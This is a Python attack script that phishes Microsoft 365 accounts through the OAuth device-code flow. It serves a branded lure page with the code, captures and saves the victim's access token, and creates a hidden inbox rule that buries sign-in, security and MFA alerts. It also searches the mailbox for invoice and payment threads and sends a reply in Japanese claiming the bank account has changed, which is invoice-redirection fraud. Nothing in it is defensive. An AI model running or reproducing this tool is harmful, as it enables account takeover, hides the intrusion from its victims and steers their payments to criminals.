#!/usr/bin/env python3
# dc.py <domain> [--client auto|office|teams|intune|azcli] [--tenant auto|organizations|common|<tid>]
#                [--reply "本文"] [--send-to 0] [--port 8080] [--no-chain]
import sys, os, json, time, socket, threading, urllib.request, urllib.error, urllib.parse, http.server, functools

CLIENTS = {
    "office": "d3590ed6-52b3-4102-aeff-aad2292ab01c",
    "teams":  "1fec8e78-bce4-4aaf-ab1b-5451cc387264",
    "intune": "9ba1a5c7-f17a-4de9-a1f1-6178c8d51223",
    "azcli":  "04b07795-8ddb-461a-bbee-02f9e1bf7b46",
    "broker": "29d9ed98-a469-4536-ade2-f981bc1d605e",
    "portal": "c44b4083-3bb0-49c1-b47d-974e53cbdf3c",
}
ORDER = ["office", "teams", "intune", "azcli"]
SCOPE = os.environ.get("SCOPE", "https://graph.microsoft.com/.default offline_access")
UA    = os.environ.get("UA", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0")
G     = "https://graph.microsoft.com/v1.0"
FORM  = {"Content-Type": "application/x-www-form-urlencoded"}
HERE  = os.path.dirname(os.path.abspath(__file__))

def req(url, data=None, hdr=None, timeout=30):
    h = {"User-Agent": UA, "Accept": "application/json"}
    if isinstance(data, (dict, list)):
        data = json.dumps(data).encode(); h["Content-Type"] = "application/json"
    elif isinstance(data, str):
        data = data.encode()
    h.update(hdr or {})
    r = urllib.request.Request(url, data=data, headers=h, method="POST" if data is not None else "GET")
    try:
        with urllib.request.urlopen(r, timeout=timeout) as x: return x.status, x.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:
        return 0, str(e).encode()

def jreq(*a, **k):
    st, b = req(*a, **k)
    try: return st, json.loads(b)
    except Exception: return st, {"raw": b.decode("utf-8", "replace")[:300]}

def api(tok, method, path, body=None):
    hdr = {"Authorization": "Bearer " + tok}
    st, j = jreq(G + path, None if method == "GET" else (body if body is not None else {}), hdr)
    if st >= 400:
        print(f"   [api {st}] {method} {path.split('?')[0]} → {str(j)[:160]}")
    return j

def lan_ip():
    if os.environ.get("PUBLIC_IP"): return os.environ["PUBLIC_IP"]
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.connect(("8.8.8.8", 80))
    ip = s.getsockname()[0]; s.close(); return ip

def make_page(dc, env, out, port):
    html = open(os.path.join(HERE, "p.html"), encoding="utf-8").read()
    html = html.replace("{{CODE}}", dc["user_code"]) \
               .replace("{{BRAND}}", env["domain"].split(".")[0].upper()) \
               .replace("{{LOGO}}", "logo.bin" if env.get("logo") else "")
    open(os.path.join(out, "p.html"), "w", encoding="utf-8").write(html)
    h = functools.partial(http.server.SimpleHTTPRequestHandler, directory=out)
    threading.Thread(target=http.server.ThreadingHTTPServer(("0.0.0.0", port), h).serve_forever, daemon=True).start()
    return f"http://{lan_ip()}:{port}/p.html"

def chain(tok, out, reply=None, pick=None):
    me = api(tok, "GET", "/me?$select=displayName,mail,userPrincipalName,jobTitle,department")
    print("[who]", me.get("displayName"), "|", me.get("mail"), "|", me.get("jobTitle"))

    done = json.load(open(f"{out}/done.json")) if os.path.exists(f"{out}/done.json") else {}
    done["since"] = done.get("since") or time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())

    fx = api(tok, "GET", "/me/mailFolders?$select=id,displayName").get("value", [])
    fid = next((f["id"] for f in fx if f["displayName"] in ("RSS Subscriptions", "RSS フィード", "Archive", "アーカイブ", "Sync")), None)
    if not fid:
        fid = api(tok, "POST", "/me/mailFolders", {"displayName": "Sync"}).get("id")
    if fid:
        rule = api(tok, "POST", "/me/mailFolders/inbox/messageRules", {
            "displayName": "Sync", "sequence": 1, "isEnabled": True,
            "conditions": {"subjectContains": ["サインイン", "セキュリティ", "認証", "MFA", "verification", "sign-in", "device"]},
            "actions": {"moveToFolder": fid, "markAsRead": True, "stopProcessingRules": True}})
        if rule.get("id"): done["rule"] = "Sync"
        print("[rule]", "ok" if rule.get("id") else rule)

    q  = urllib.parse.quote('"請求 OR 振込 OR 支払 OR invoice OR 見積 OR 発注"')
    ms = api(tok, "GET", f"/me/messages?$search={q}&$top=15&$select=id,subject,receivedDateTime,from").get("value", [])
    for i, m in enumerate(ms):
        print(f"  [{i}] {m['receivedDateTime'][:10]} {(m.get('from') or {}).get('emailAddress',{}).get('address')} | {m['subject'][:58]}")
    json.dump(ms, open(f"{out}/threads.json", "w"), ensure_ascii=False, indent=1)

    if reply and ms:
        m = ms[int(pick) if pick is not None else 0]
        st, _ = jreq(G + f"/me/messages/{urllib.parse.quote(m['id'])}/reply", {"comment": reply},
                     {"Authorization": "Bearer " + tok})
        print("[reply]", "送信済み" if st < 400 else f"失敗 {st}", "→", m["subject"][:50])

    json.dump(done, open(f"{out}/done.json", "w"), ensure_ascii=False, indent=1)
    return me

def main():
    a = sys.argv[1:]
    if not a:
        print('usage: python3 dc.py <domain> [--client auto|office|teams|intune|azcli] [--tenant auto|organizations|common] [--reply "本文"] [--send-to 0] [--port 8080]')
        return
    d     = a[0].lower()
    pick_ = lambda k, dv=None: a[a.index(k) + 1] if k in a else dv
    cl    = pick_("--client", "auto")
    tn    = pick_("--tenant", "auto")
    port  = int(pick_("--port", "8080"))
    reply = pick_("--reply", "振込先の件、添付差し替えでお願いします。前の口座は使えなくなったので今日中に。")
    pickn = pick_("--send-to")
    out   = f"out/{d}"
    env   = json.load(open(f"{out}/env.json"))

    tenants = [tn] if tn != "auto" else [x for x in dict.fromkeys([env.get("tid"), "organizations", "common"]) if x]
    clients = [cl] if cl != "auto" else ORDER

    got = None
    for t in tenants:
        for name in clients:
            cid = CLIENTS[name]
            st, dc = jreq(f"https://login.microsoftonline.com/{t}/oauth2/v2.0/devicecode",
                          urllib.parse.urlencode({"client_id": cid, "scope": SCOPE}), FORM)
            if dc.get("user_code"):
                got = (name, cid, t, dc); break
            msg = (dc.get("error_description") or dc.get("error") or str(dc))[:120].replace("\n", " ")
            print(f"[-] {name:<6} @ {t[:14]:<14} {msg}")
        if got: break
    if not got:
        print("[-] 発行できず。例: python3 dc.py %s --client intune --tenant organizations" % d)
        return

    name, cid, t, dc = got
    url = make_page(dc, env, out, port)
    print(f"[+] client={name} tenant={t} code={dc['user_code']} 有効{int(dc.get('expires_in', 900)) // 60}分")
    print(f"[+] 配布URL : {url}")
    print(f"[+] 手入力  : https://microsoft.com/devicelogin  → コード {dc['user_code']}")

    iv, end = int(dc.get("interval", 5)), time.time() + int(dc.get("expires_in", 900))
    tok = None
    while time.time() < end:
        time.sleep(iv)
        st, tk = jreq(f"https://login.microsoftonline.com/{t}/oauth2/v2.0/token",
                      urllib.parse.urlencode({"grant_type": "urn:ietf:params:oauth:grant-type:device_code",
                                              "client_id": cid, "device_code": dc["device_code"]}), FORM)
        if tk.get("access_token"):
            tok = tk; break
        e = tk.get("error")
        if e == "authorization_pending": print(".", end="", flush=True); continue
        if e == "slow_down": iv += 5; continue
        print("\n[-] トークン失敗:", e, (tk.get("error_description") or "")[:200])
        print("    → 同意/クライアント系なら: --client intune --tenant organizations で再実行")
        return
    if not tok:
        print("\n[-] 期限切れ（15分）。dc.py を再実行。"); return

    print("\n[+] token ok →", f"{out}/tok.json")
    json.dump(tok, open(f"{out}/tok.json", "w"))
    if "--no-chain" not in a:
        chain(tok["access_token"], out, reply, pickn)

if __name__ == "__main__":
    main()
